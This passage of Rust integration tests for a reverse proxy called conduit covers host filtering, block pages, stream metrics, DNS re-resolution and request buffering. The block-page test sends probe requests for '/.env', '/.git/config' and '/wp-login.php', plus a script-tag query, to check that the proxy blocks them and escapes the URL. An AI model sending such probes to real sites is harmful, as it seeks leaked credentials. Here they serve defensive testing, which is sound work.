                .body(())
                .unwrap()
        };
        let (resp, _) = h2.send_request(get("/wp-login.php"), true).unwrap();
        let refused = resp.await.map(|r| r.status().as_u16());
        let mut h2 = h2.ready().await.unwrap();
        let (resp, _) = h2.send_request(get("/ok"), true).unwrap();
        (refused, resp.await.map(|r| r.status().as_u16()).ok())
    });
    let err = refused.expect_err("an answer to a 444 stream");
    assert!(err.is_reset(), "{err}");
    assert_eq!(next, Some(200));

    // The access log says 444, as nginx's does.
    wait_until("access log lines", Duration::from_secs(5), || {
        std::fs::read_to_string(dir.join("access.log"))
            .is_ok_and(|l| l.matches("\"status\":444").count() >= 3)
    });
}

/// `default_site.hosts`: the default page only for the host names listed; every other host
/// no site serves (a domain someone else pointed here, a bare address) gets no answer.
#[test]
fn default_site_hosts_closes_the_others() {
    let (up, _) = echo_upstream();
    let dir = test_dir("default-hosts");
    let port = free_port();
    let page = dir.join("default.html");
    std::fs::write(&page, "<p>internal only</p>").unwrap();
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server: {{ threads: 1, shutdown_grace: 1s, pid_file: {d}/conduit.pid, upgrade_sock: {d}/upgrade.sock }}
listen: {{ http: ["127.0.0.1:{port}"] }}
default_site: {{ page: {p}, hosts: [intra.test, "*.corp.test"] }}
sites:
  - id: s
    hosts: [s.test]
    upstream: "http://127.0.0.1:{up}"
"#,
            d = dir.display(),
            p = page.display()
        ),
    )
    .unwrap();
    let _p = Proxy {
        child: spawn(&cfg, &[], "stderr.log"),
        dir: dir.clone(),
    };
    wait_for_port(port);
    for host in ["intra.test", "ticket.corp.test"] {
        let r = http(port, host, "/", &[]);
        assert_eq!(
            (r.status, r.body.contains("internal only")),
            (200, true),
            "{host}"
        );
    }
    for host in ["foreign.example", "corp.test", "127.0.0.1"] {
        let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
        s.write_all(request("/", host, &[]).as_bytes()).unwrap();
        assert_eq!(read_all(&mut s), b"", "{host}");
    }
    assert_eq!(http(port, "s.test", "/ok", &[]).status, 200);
}
#[test]
fn block_page_tells_the_client_why() {
    let (up, _) = echo_upstream();
    let dir = test_dir("block-page");
    let port = free_port();
    let cfg = dir.join("conduit.yaml");
    let template = dir.join("blocked.html");
    std::fs::write(
        &template,
        "<p>{{status}} {{reason}} {{lang}} {{url}} {{request_id}} {{contact}}</p>",
    )
    .unwrap();
    std::fs::write(
        &cfg,
        format!(
            r#"
server: {{ threads: 1, shutdown_grace: 1s, pid_file: {d}/conduit.pid, upgrade_sock: {d}/upgrade.sock }}
listen: {{ http: ["127.0.0.1:{port}"] }}
access_log: {{ path: {d}/access.log }}
defaults:
  block_page: {{ contact: security@example.com }}
sites:
  - id: s
    hosts: [s.test]
    upstream: "http://127.0.0.1:{up}"
    plugins:
      - block_exploits: {{}}
      - rules:
          - {{ match: {{ path: {{ prefix: /admin }} }}, action: {{ deny: 403 }} }}
          - {{ match: {{ path: {{ prefix: /hidden }} }}, action: {{ deny: 404 }} }}
      - rate_limit: {{ requests: 1, per: 1m, match: {{ path: {{ prefix: /limited }} }} }}
  - id: walled
    hosts: [walled.test]
    upstream: "http://127.0.0.1:{up}"
    block_page: {{ language: id }}
    plugins:
      - ip_filter: {{ deny: [127.0.0.0/8] }}
  - id: plain
    hosts: [plain.test]
    upstream: "http://127.0.0.1:{up}"
    block_page: off
    plugins:
      - block_exploits: {{}}
  - id: custom
    hosts: [custom.test]
    upstream: "http://127.0.0.1:{up}"
    block_page: {{ template: {t} }}
    plugins:
      - block_exploits: {{}}
"#,
            d = dir.display(),
            t = template.display()
        ),
    )
    .unwrap();
    let _p = Proxy {
        child: spawn(&cfg, &[], "stderr.log"),
        dir: dir.clone(),
    };
    wait_for_port(port);

    // An exploit: the page explains, shows the URL escaped, the request id the response
    // carries, the contact; it names no rule and no product, and allows no script.
    let r = http(
        port,
        "s.test",
        "/.env?q=%3Cscript%3E",
        &[
            ("Accept", "text/html"),
            ("Accept-Language", "en-US,en;q=0.9"),
        ],
    );
    assert_eq!(r.status, 403);
    assert_eq!(r.header("content-type"), Some("text/html; charset=utf-8"));
    assert_eq!(r.header("cache-control"), Some("no-store, no-transform"));
    assert!(
        r.header("content-security-policy")
            .unwrap()
            .contains("default-src 'none'")
    );
    let id = r.header("x-request-id").unwrap().to_owned();
    assert!(r.body.contains("Request blocked"), "{}", r.body);
    assert!(r.body.contains("http://s.test/.env<"), "{}", r.body);
    assert!(r.body.contains(&id));
    assert!(r.body.contains("href=\"mailto:security@example.com\""));
    for word in ["dotfiles", "block_exploits", "conduit", "<script", "q="] {
        assert!(
            !r.body.to_ascii_lowercase().contains(word),
            "{word}: {}",
            r.body
        );
    }
    // In Indonesian for a browser that asks, as JSON for an API client.
    let r = http(
        port,
        "s.test",
        "/.git/config",
        &[("Accept-Language", "id-ID,id;q=0.9")],
    );
    assert!(r.body.contains("Permintaan diblokir"), "{}", r.body);
    assert_eq!(r.header("content-language"), Some("id"));
    let r = http(port, "s.test", "/.env", &[("Accept", "application/json")]);
    let v: serde_json::Value = serde_json::from_str(&r.body).unwrap();
    assert_eq!(v["error"], "request_blocked");
    assert_eq!(v["status"], 403);
    assert_eq!(v["request_id"], r.header("x-request-id").unwrap());
    assert_eq!(v["contact"], "security@example.com");

    // A deny rule with 403 gets the page; one with 404 hides the path behind a plain 404.
    let r = http(port, "s.test", "/admin", &[]);
    assert_eq!(r.status, 403);
    assert!(r.body.contains("Request blocked"), "{}", r.body);
    let r = http(port, "s.test", "/hidden", &[]);
    assert_eq!(r.status, 404);
    assert!(r.body.contains("<h1>404 Not Found</h1>"), "{}", r.body);
    // conduit's own status pages may be cached as their status allows, not rewritten.
    assert_eq!(r.header("cache-control"), Some("no-transform"));
    assert!(!r.body.contains("blocked"));

    // A limit: 429 with its Retry-After, and the page says to wait.
    assert_eq!(http(port, "s.test", "/limited", &[]).status, 200);
    let r = http(port, "s.test", "/limited", &[]);
    assert_eq!(r.status, 429);
    assert_eq!(r.header("retry-after"), Some("60"));
    assert!(r.body.contains("Too many requests"), "{}", r.body);
    assert!(r.body.contains(">Try again</a>"), "{}", r.body);
    assert!(
        r.body.contains("You can try again in 60 seconds."),
        "{}",
        r.body
    );

    // An address refused, on a site set to Indonesian whatever the client asks.
    let r = http(port, "walled.test", "/", &[("Accept-Language", "en")]);
    assert_eq!(r.status, 403);
    assert!(r.body.contains("Akses diblokir"), "{}", r.body);
    assert!(
        r.body.contains("mailto:security@example.com"),
        "defaults' contact"
    );

    // block_page: off keeps the plain status page.
    let r = http(port, "plain.test", "/.env", &[]);
    assert_eq!(r.status, 403);
    assert!(r.body.contains("<h1>403 Forbidden</h1>"), "{}", r.body);

    // An operator's template, filled (escaping is covered by the unit tests: the request
    // line cannot carry a raw `<`, so the URL shows the path as sent).
    let r = http(port, "custom.test", "/.env/%3Cb%3E", &[]);
    assert_eq!(r.status, 403);
    let id = r.header("x-request-id").unwrap();
    assert_eq!(
        r.body,
        format!(
            "<p>403 security en http://custom.test/.env/%3Cb%3E {id} \
             <a href=\"mailto:security@example.com\">security@example.com</a></p>"
        )
    );
    assert_eq!(r.header("content-security-policy"), None);

    // HEAD: the length of the page, no body.
    let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
    s.write_all(b"HEAD /.env HTTP/1.1\r\nHost: s.test\r\nConnection: close\r\n\r\n")
        .unwrap();
    let head = String::from_utf8(read_all(&mut s)).unwrap();
    assert!(head.starts_with("HTTP/1.1 403"), "{head}");
    assert!(head.ends_with("\r\n\r\n"), "a body after HEAD: {head}");
    let len: usize = head
        .lines()
        .find_map(|l| {
            l.to_ascii_lowercase()
                .strip_prefix("content-length: ")
                .map(|v| v.trim().parse().unwrap())
        })
        .unwrap();
    assert!(len > 1000, "{len}");

    // The access log names what refused, including ip_filter and rules.
    wait_until("access log lines", Duration::from_secs(5), || {
        std::fs::read_to_string(dir.join("access.log")).is_ok_and(|l| {
            l.contains("\"blocked_by\":\"ip_filter\"")
                && l.contains("\"blocked_by\":\"rules\"")
                && l.contains("\"blocked_by\":\"block_exploits:dotfiles\"")
        })
    });
}

#[test]
fn long_lived_responses_stay_out_of_latency() {
    let (ws_up, _) = upgrade_upstream();
    let (plain_up, _) = echo_upstream();
    // Server-Sent Events: one event, then the stream stays open until released.
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let sse_up = listener.local_addr().unwrap().port();
    let (release, released) = std::sync::mpsc::channel::<()>();
    thread::spawn(move || {
        if let Some(Ok(mut stream)) = listener.incoming().next() {
            let _ = read_head(&mut stream);
            stream
                .write_all(
                    b"HTTP/1.1 200 OK\r\nContent-Type: text/event-stream; charset=utf-8\r\n\
                      Transfer-Encoding: chunked\r\n\r\n10\r\ndata: one\n\n\n\n\r\n",
                )
                .unwrap();
            let _ = released.recv_timeout(Duration::from_secs(20));
            let _ = stream.write_all(b"0\r\n\r\n");
        }
    });
    let dir = test_dir("streams");
    let (port, admin) = (free_port(), free_port());
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server: {{ threads: 2, shutdown_grace: 1s, pid_file: {d}/conduit.pid, upgrade_sock: {d}/upgrade.sock }}
listen: {{ http: ["127.0.0.1:{port}"] }}
admin: {{ listen: "127.0.0.1:{admin}" }}
upstreams:
  checked: {{ backends: ["http://127.0.0.1:{plain_up}"], health_check: {{ type: tcp, interval: 1s }} }}
sites:
  - {{ id: plain, hosts: [plain.test], upstream: checked }}
  - {{ id: ws, hosts: [ws.test], upstream: "http://127.0.0.1:{ws_up}", upgrade: any }}
  - {{ id: sse, hosts: [sse.test], upstream: "http://127.0.0.1:{sse_up}" }}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _p = Proxy {
        child: spawn(&cfg, &[], "stderr.log"),
        dir: dir.clone(),
    };
    wait_for_port(port);
    let metrics = || http(admin, "localhost", "/metrics", &[]).body;
    let value = |m: &str, name: &str, labels: &[&str]| metric(m, name, labels).unwrap_or(-1.0);

    assert_eq!(http(port, "plain.test", "/", &[]).status, 200);
    // A WebSocket, another upgrade (Tailscale's control protocol) and an event stream, open.
    let (mut ws, head) = open_upgrade(port, &websocket_request("ws.test"));
    assert!(head.starts_with("HTTP/1.1 101"), "{head}");
    echo(&mut ws, b"ping");
    let (mut ts, head) = open_upgrade(port, &tailscale_request("ws.test"));
    assert!(head.starts_with("HTTP/1.1 101"), "{head}");
    echo(&mut ts, b"ctrl");
    let mut sse = TcpStream::connect(("127.0.0.1", port)).unwrap();
    sse.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    sse.write_all(b"GET /events HTTP/1.1\r\nHost: sse.test\r\nAccept: text/event-stream\r\n\r\n")
        .unwrap();
    let mut got = Vec::new();
    let mut buf = [0u8; 1024];
    while !String::from_utf8_lossy(&got).contains("data: one") {
        let n = sse.read(&mut buf).unwrap();
        assert!(n > 0, "{}", String::from_utf8_lossy(&got));
        got.extend_from_slice(&buf[..n]);
    }

    // While open they are streams, not requests in flight.
    let m = metrics();
    assert_eq!(
        value(&m, "conduit_streams_open", &[r#"kind="websocket""#]),
        1.0,
        "{m}"
    );
    assert_eq!(
        value(&m, "conduit_streams_open", &[r#"kind="upgrade""#]),
        1.0
    );
    assert_eq!(value(&m, "conduit_streams_open", &[r#"kind="sse""#]), 1.0);
    assert_eq!(value(&m, "conduit_requests_in_flight", &[]), 0.0);

    // Held well past any request's latency, then closed.
    thread::sleep(Duration::from_millis(1500));
    drop(ws);
    drop(ts);
    release.send(()).unwrap();
    let mut rest = Vec::new();
    let _ = sse.read_to_end(&mut rest);
    drop(sse);
    wait_until("the streams to end", Duration::from_secs(10), || {
        let m = metrics();
        ["websocket", "upgrade", "sse"].iter().all(|k| {
            let kind = format!(r#"kind="{k}""#);
            value(&m, "conduit_streams_total", &[&kind]) == 1.0
                && value(&m, "conduit_streams_open", &[&kind]) == 0.0
        })
    });
    let m = metrics();
    assert_eq!(value(&m, "conduit_requests_in_flight", &[]), 0.0, "{m}");
    // Counted as responses with their status...
    assert_eq!(
        value(
            &m,
            "conduit_requests_total",
            &[r#"site="ws""#, r#"code="1xx""#]
        ),
        2.0
    );
    assert_eq!(
        value(
            &m,
            "conduit_requests_total",
            &[r#"site="sse""#, r#"code="2xx""#]
        ),
        1.0
    );
    // ...timed apart, and kept out of the request latency.
    for (site, kind) in [("ws", "websocket"), ("ws", "upgrade"), ("sse", "sse")] {
        let labels = [&*format!(r#"site="{site}""#), &*format!(r#"kind="{kind}""#)];
        assert_eq!(
            value(&m, "conduit_stream_duration_seconds_count", &labels),
            1.0
        );
        assert!(
            value(&m, "conduit_stream_duration_seconds_sum", &labels) >= 1.4,
            "{kind}"
        );
    }
    for site in ["ws", "sse"] {
        assert_eq!(
            value(
                &m,
                "conduit_request_duration_seconds_count",
                &[&format!(r#"site="{site}""#)]
            ),
            0.0,
            "{site}"
        );
    }
    assert_eq!(
        value(
            &m,
            "conduit_request_duration_seconds_count",
            &[r#"site="plain""#]
        ),
        1.0
    );

    // /status says which backends a health check looks at.
    let s = status_json(admin);
    let pool = |name: &str| {
        s["upstreams"]
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["name"] == name)
            .unwrap()["backends"][0]
            .clone()
    };
    assert_eq!(pool("checked")["checked"], true);
    assert_eq!(pool("site:ws")["checked"], false);
    assert_eq!(pool("site:ws")["healthy"], true);
}

/// A DNS server on 127.0.0.1 for one name: A records from `answer` (none: NXDOMAIN;
/// `None` in the outer option: no reply at all).
fn dns_server(name: &'static str, answer: Arc<Mutex<Option<Vec<std::net::Ipv4Addr>>>>) -> u16 {
    let sock = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    let port = sock.local_addr().unwrap().port();
    thread::spawn(move || {
        let mut buf = [0u8; 512];
        while let Ok((n, from)) = sock.recv_from(&mut buf) {
            let q = &buf[..n];
            // The question: labels from byte 12, then type and class.
            let mut at = 12;
            let mut labels = Vec::new();
            while at < n && q[at] != 0 {
                let l = q[at] as usize;
                labels.push(String::from_utf8_lossy(&q[at + 1..at + 1 + l]).to_lowercase());
                at += 1 + l;
            }
            let end = at + 5;
            let qtype = u16::from_be_bytes([q[at + 1], q[at + 2]]);
            let Some(ips) = answer.lock().unwrap().clone() else {
                continue;
            };
            let ours = labels.join(".") == name;
            let records: Vec<_> = if ours && qtype == 1 {
                ips.clone()
            } else {
                Vec::new()
            };
            let rcode = if !ours || ips.is_empty() { 3 } else { 0 };
            let mut r = Vec::new();
            r.extend_from_slice(&q[0..2]);
            r.extend_from_slice(&[0x81, 0x80 | rcode, 0, 1]);
            r.extend_from_slice(&(records.len() as u16).to_be_bytes());
            r.extend_from_slice(&[0, 0, 0, 0]);
            r.extend_from_slice(&q[12..end]);
            for ip in records {
                r.extend_from_slice(&[0xc0, 12, 0, 1, 0, 1, 0, 0, 0, 1, 0, 4]);
                r.extend_from_slice(&ip.octets());
            }
            let _ = sock.send_to(&r, from);
        }
    });
    port
}

/// HTTP servers on 127.0.0.2 and 127.0.0.3, one port for both, answering their address.
fn two_backends() -> u16 {
    for _ in 0..50 {
        let a = TcpListener::bind("127.0.0.2:0").unwrap();
        let port = a.local_addr().unwrap().port();
        let Ok(b) = TcpListener::bind(("127.0.0.3", port)) else {
            continue;
        };
        for (l, who) in [(a, "two"), (b, "three")] {
            thread::spawn(move || {
                for s in l.incoming() {
                    let Ok(mut s) = s else { continue };
                    thread::spawn(move || {
                        let mut reader = BufReader::new(s.try_clone().unwrap());
                        loop {
                            let mut line = String::new();
                            if reader.read_line(&mut line).unwrap_or(0) == 0 {
                                return;
                            }
                            if line == "\r\n" {
                                let body = who;
                                let _ = s.write_all(
                                    format!(
                                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n{body}",
                                        body.len()
                                    )
                                    .as_bytes(),
                                );
                            }
                        }
                    });
                }
            });
        }
        return port;
    }
    panic!("no common port on 127.0.0.2 and 127.0.0.3");
}

#[test]
fn resolve_interval_follows_a_moving_backend() {
    let answer: Arc<Mutex<Option<Vec<std::net::Ipv4Addr>>>> = Arc::new(Mutex::new(Some(vec![])));
    let dns = dns_server("app.test", answer.clone());
    let up = two_backends();
    let dir = test_dir("resolve-interval");
    let (port, admin) = (free_port(), free_port());
    let cfg = dir.join("conduit.yaml");
    let config = |interval: &str| {
        format!(
            r#"
server: {{ threads: 1, shutdown_grace: 1s, pid_file: {d}/conduit.pid, upgrade_sock: {d}/upgrade.sock }}
listen: {{ http: ["127.0.0.1:{port}"] }}
admin: {{ listen: "127.0.0.1:{admin}" }}
access_log: {{ path: {d}/access.log }}
resolver: {{ addresses: ["127.0.0.1:{dns}"], timeout: 300ms, ipv6: false }}
upstreams:
  app: {{ backends: ["http://app.test:{up}"], retries: 0{interval} }}
sites:
  - {{ id: s, hosts: [s.test], upstream: app }}
"#,
            d = dir.display()
        )
    };
    let check = |text: &str| {
        std::fs::write(&cfg, text).unwrap();
        Command::new(env!("CARGO_BIN_EXE_conduit"))
            .die_with_tests()
            .args(["check", "-c"])
            .arg(&cfg)
            .output()
            .unwrap()
    };
    // The name does not exist yet. Without resolve_interval that is an error ...
    let out = check(&config(""));
    assert!(!out.status.success());
    assert!(String::from_utf8_lossy(&out.stderr).contains("NXDOMAIN"));
    // ... with it a warning, and conduit starts (a container that is not up yet).
    let out = check(&config(", resolve_interval: 1s"));
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let text =
        String::from_utf8_lossy(&out.stdout).into_owned() + &String::from_utf8_lossy(&out.stderr);
    assert!(
        text.contains("does not resolve yet") && text.contains("no address yet"),
        "{text}"
    );
    let _p = Proxy {
        child: spawn(&cfg, &[], "stderr.log"),
        dir: dir.clone(),
    };
    wait_for_port(port);
    assert_eq!(http(port, "s.test", "/", &[]).status, 502);

    let body = || http(port, "s.test", "/", &[]).body;
    let ip = |s: &str| s.parse::<std::net::Ipv4Addr>().unwrap();
    // It appears, then moves: each within an interval or two.
    *answer.lock().unwrap() = Some(vec![ip("127.0.0.2")]);
    wait_until("the backend appears", Duration::from_secs(5), || {
        body() == "two"
    });
    *answer.lock().unwrap() = Some(vec![ip("127.0.0.3")]);
    wait_until("the backend moves", Duration::from_secs(5), || {
        body() == "three"
    });
    for _ in 0..10 {
        assert_eq!(body(), "three");
    }
    // The DNS server stops answering: the last addresses stay in use.
    *answer.lock().unwrap() = None;
    wait_until("the failure is reported", Duration::from_secs(5), || {
        let s = status_json(admin);
        let pool = s["upstreams"]
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["name"] == "app")
            .unwrap()
            .clone();
        pool["resolve"]["error"]
            .as_str()
            .is_some_and(|e| e.contains("keeping 127.0.0.3"))
            && pool["backends"][0]["address"] == format!("127.0.0.3:{up}")
    });
    for _ in 0..10 {
        assert_eq!(body(), "three");
    }
    let metrics = http(admin, "localhost", "/metrics", &[]).body;
    let changed = metric(
        &metrics,
        "conduit_upstream_resolutions_total",
        &["pool=\"app\"", "outcome=\"changed\""],
    );
    assert!(changed.is_some_and(|n| n >= 2.0), "{changed:?}");
    // The address it left has no series any more.
    assert!(
        !metrics.contains(&format!("backend=\"127.0.0.2:{up}\"")),
        "{metrics}"
    );
    let log = std::fs::read_to_string(dir.join("stderr.log")).unwrap();
    assert!(log.contains("upstream app: backends now"), "{log}");
}

/// What `buffering_upstream` saw of one request.
#[derive(Clone, Debug)]
struct Seen {
    host: String,
    /// When its header was complete.
    header_at: Instant,
    expect: bool,
    len: usize,
}

/// Reads each request (Content-Length or chunked), notes when its header arrived, and
/// answers with the body's length and SHA-256.
fn buffering_upstream() -> (u16, Arc<Mutex<Vec<Seen>>>) {
    fn serve(stream: TcpStream, seen: &Mutex<Vec<Seen>>) -> Option<()> {
        let mut r = BufReader::new(stream.try_clone().ok()?);
        let mut w = stream;
        loop {
            let mut head = Vec::new();
            loop {
                let mut line = String::new();
                if r.read_line(&mut line).ok()? == 0 {
                    return None;
                }
                if line == "\r\n" {
                    break;
                }
                head.push(line.to_ascii_lowercase());
            }
            let header_at = Instant::now();
            let header = |name: &str| {
                head.iter()
                    .find_map(|l| l.strip_prefix(name).map(|v| v.trim().to_string()))
            };
            let mut body = Vec::new();
            if header("transfer-encoding:").as_deref() == Some("chunked") {
                loop {
                    let mut line = String::new();
                    r.read_line(&mut line).ok()?;
                    let size = usize::from_str_radix(line.trim().split(';').next()?, 16).ok()?;
                    let start = body.len();
                    body.resize(start + size, 0);
                    r.read_exact(&mut body[start..]).ok()?;
                    r.read_line(&mut String::new()).ok()?;
                    if size == 0 {
                        break;
                    }
                }
            } else if let Some(len) = header("content-length:") {
                body.resize(len.parse().ok()?, 0);
                r.read_exact(&mut body).ok()?;
            }
            seen.lock().unwrap().push(Seen {
                // Without the port an HTTP/2 client's :authority brings along.
                host: header("host:")
                    .map(|h| h.split(':').next().unwrap_or_default().to_string())
                    .unwrap_or_default(),
                header_at,
                expect: header("expect:").is_some(),
                len: body.len(),
            });
            let answer = format!("{} {}", body.len(), hex(&openssl::sha::sha256(&body)));
            w.write_all(
                format!(
                    "HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n{answer}",
                    answer.len()
                )
                .as_bytes(),
            )
            .ok()?;
        }
    }
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let seen = Arc::new(Mutex::new(Vec::new()));
    let s = seen.clone();
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let s = s.clone();
            thread::spawn(move || serve(stream, &s));
        }
    });
    (port, seen)
}

/// Sends `body` in four pieces 300 ms apart (chunked or with a Content-Length) and returns the
/// status, the answer, and when the last piece left.
fn slow_upload(
    port: u16,
    host: &str,
    extra: &str,
    body: &[u8],
    chunked: bool,
) -> (u16, String, Instant) {
    let s = TcpStream::connect(("127.0.0.1", port)).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(20))).unwrap();
    let mut w = s.try_clone().unwrap();
    let mut r = BufReader::new(s);
    let framing = if chunked {
        "Transfer-Encoding: chunked".to_string()
    } else {
        format!("Content-Length: {}", body.len())
    };
    w.write_all(
        format!("POST /up HTTP/1.1\r\nHost: {host}\r\n{framing}\r\n{extra}\r\n").as_bytes(),
    )
    .unwrap();
    if extra.to_ascii_lowercase().contains("100-continue") {
        let mut line = String::new();
        r.read_line(&mut line).unwrap();
        assert!(line.starts_with("HTTP/1.1 100"), "{host}: {line:?}");
        r.read_line(&mut line).unwrap();
    }
    let mut last = Instant::now();
    for (i, piece) in body.chunks(body.len().div_ceil(4)).enumerate() {
        if i > 0 {
            thread::sleep(Duration::from_millis(300));
        }
        last = Instant::now();
        // A refused body (413) may be cut off by conduit: write errors are left to the status.
        if chunked {
            let _ = w.write_all(format!("{:x}\r\n", piece.len()).as_bytes());
            let _ = w.write_all(piece);
            let _ = w.write_all(b"\r\n");
        } else {
            let _ = w.write_all(piece);
        }
    }
    if chunked {
        let _ = w.write_all(b"0\r\n\r\n");
    }
    let mut status = String::new();
    if r.read_line(&mut status).is_err() || status.is_empty() {
        return (0, String::new(), last);
    }
    let mut len = 0;
    loop {
        let mut line = String::new();
        r.read_line(&mut line).unwrap();
        if line == "\r\n" {
            break;
        }
        if let Some(v) = line.to_ascii_lowercase().strip_prefix("content-length:") {
            len = v.trim().parse().unwrap();
        }
    }
    let mut resp = vec![0; len];
    r.read_exact(&mut resp).unwrap();
    let code = status.split_whitespace().nth(1).unwrap().parse().unwrap();
    (code, String::from_utf8_lossy(&resp).into_owned(), last)
}

/// An h2c upstream like `buffering_upstream`: notes when each request's header arrived (host
/// from `:authority`) and answers with the body's length and SHA-256.
fn buffering_h2c_upstream(seen: Arc<Mutex<Vec<Seen>>>) -> u16 {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    listener.set_nonblocking(true).unwrap();
    thread::spawn(move || {
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async move {
            let listener = tokio::net::TcpListener::from_std(listener).unwrap();
            loop {
                let Ok((tcp, _)) = listener.accept().await else {
                    continue;
                };
                let seen = seen.clone();
                tokio::spawn(async move {
                    let Ok(mut conn) = h2::server::handshake(tcp).await else {
                        return;
                    };
                    while let Some(Ok((req, mut respond))) = conn.accept().await {
                        let header_at = Instant::now();
                        let seen = seen.clone();
                        tokio::spawn(async move {
                            let host = req.uri().host().unwrap_or_default().to_string();
                            let expect = req.headers().contains_key("expect");
                            let mut body = req.into_body();
                            let mut data = Vec::new();
                            while let Some(Ok(chunk)) = body.data().await {
                                let _ = body.flow_control().release_capacity(chunk.len());
                                data.extend_from_slice(&chunk);
                            }
                            seen.lock().unwrap().push(Seen {
                                host,
                                header_at,
                                expect,
                                len: data.len(),
                            });
                            let answer =
                                format!("{} {}", data.len(), hex(&openssl::sha::sha256(&data)));
                            let resp = http::Response::builder()
                                .status(200)
                                .header("content-length", answer.len())
                                .body(())
                                .unwrap();
                            if let Ok(mut send) = respond.send_response(resp, false) {
                                let _ = send.send_data(bytes::Bytes::from(answer), true);
                            }
                        });
                    }
                });
            }
        });
    });
    port
}

/// `slow_upload` over h2c: the body in four DATA frames 300 ms apart, with or without a
/// content-length.
fn slow_upload_h2(port: u16, host: &str, body: &[u8], with_length: bool) -> (u16, String, Instant) {
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .unwrap();
    rt.block_on(async {
        let tcp = tokio::net::TcpStream::connect(("127.0.0.1", port))
            .await
            .unwrap();
        let (h2, conn) = h2::client::handshake(tcp).await.unwrap();
        tokio::spawn(async move {
            let _ = conn.await;
        });
        let mut h2 = h2.ready().await.unwrap();
        let mut req = http::Request::builder()
            .method("POST")
            .uri(format!("http://{host}:{port}/up"));
        if with_length {
            req = req.header("content-length", body.len().to_string());
        }
        let (resp, mut send) = h2.send_request(req.body(()).unwrap(), false).unwrap();
        let mut last = Instant::now();
        let pieces: Vec<_> = body.chunks(body.len().div_ceil(4)).collect();
        for (i, piece) in pieces.iter().enumerate() {
            if i > 0 {
                tokio::time::sleep(Duration::from_millis(300)).await;
            }
            last = Instant::now();
            send.reserve_capacity(piece.len());
            let mut rest = bytes::Bytes::copy_from_slice(piece);
            while !rest.is_empty() {
                let cap = std::future::poll_fn(|cx| send.poll_capacity(cx))
                    .await
                    .unwrap()
                    .unwrap();
                let now = rest.split_to(cap.min(rest.len()));
                send.send_data(now, false).unwrap();
            }
        }
        send.send_data(bytes::Bytes::new(), true).unwrap();
        let resp = resp.await.unwrap();
        let (parts, mut body) = resp.into_parts();
        let mut data = Vec::new();
        while let Some(chunk) = body.data().await {
            let chunk = chunk.unwrap();
            let _ = body.flow_control().release_capacity(chunk.len());
            data.extend_from_slice(&chunk);
        }
        (
            parts.status.as_u16(),
            String::from_utf8_lossy(&data).into_owned(),
            last,
        )
    })
}

/// `request_buffering`: the upstream gets the request only once the body is in (up to the
/// site's size), with every framing, `Expect: 100-continue` answered by conduit, a dead
/// backend retried with the buffered body, gRPC and oversized bodies streamed as before; and
/// the same from an HTTP/2 client, and to an h2c upstream.
#[test]
fn request_buffering() {
    let dir = test_dir("request-buffering");
    let (up, seen) = buffering_upstream();
    let up_h2 = buffering_h2c_upstream(seen.clone());
    let dead = free_port();
    let (http_port, admin) = (free_port(), free_port());
    std::fs::create_dir_all(dir.join("body")).unwrap();
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 2
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
  h2c: true
admin:
  listen: "127.0.0.1:{admin}"
access_log:
  path: {d}/access.log
defaults:
  request_buffering: 512k
  request_body_temp_dir: {d}/body
upstreams:
  flaky:
    backends: ["http://127.0.0.1:{dead}", "http://127.0.0.1:{up}"]
sites:
  - id: buffered
    hosts: [buf.test]
    upstream: http://127.0.0.1:{up}
  - id: small
    hosts: [small.test]
    upstream: http://127.0.0.1:{up}
    request_buffering: 1k
  - id: streamed
    hosts: [stream.test]
    upstream: http://127.0.0.1:{up}
    request_buffering: off
  - id: limited
    hosts: [limit.test]
    upstream: http://127.0.0.1:{up}
    max_body_size: 100k
  - id: retried
    hosts: [retry.test]
    upstream: flaky
  - id: spilled
    hosts: [spill.test]
    upstream: http://127.0.0.1:{up}
    request_body_memory: 16k
  - id: spilled-retried
    hosts: [retry-spill.test]
    upstream: flaky
    request_body_memory: 16k
  - id: spilled-h2
    hosts: [h2-spill.test]
    upstream: h2c://127.0.0.1:{up_h2}
    request_body_memory: 16k
  - id: h2
    hosts: [h2.test]
    upstream: h2c://127.0.0.1:{up_h2}
  - id: h2-streamed
    hosts: [h2s.test]
    upstream: h2c://127.0.0.1:{up_h2}
    request_buffering: off
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let want = |body: &[u8]| format!("{} {}", body.len(), hex(&openssl::sha::sha256(body)));
    let last_seen = |host: &str| {
        seen.lock()
            .unwrap()
            .iter()
            .rev()
            .find(|s| s.host == host)
            .cloned()
            .unwrap()
    };
    // 200 KiB: more than Pingora's own 64 KiB retry buffer.
    let body = noise(200 * 1024, 3);

    // Buffered: the upstream sees the header only after the last piece left the client.
    for chunked in [false, true] {
        let (status, answer, last) = slow_upload(http_port, "buf.test", "", &body, chunked);
        assert_eq!((status, answer), (200, want(&body)), "chunked {chunked}");
        let s = last_seen("buf.test");
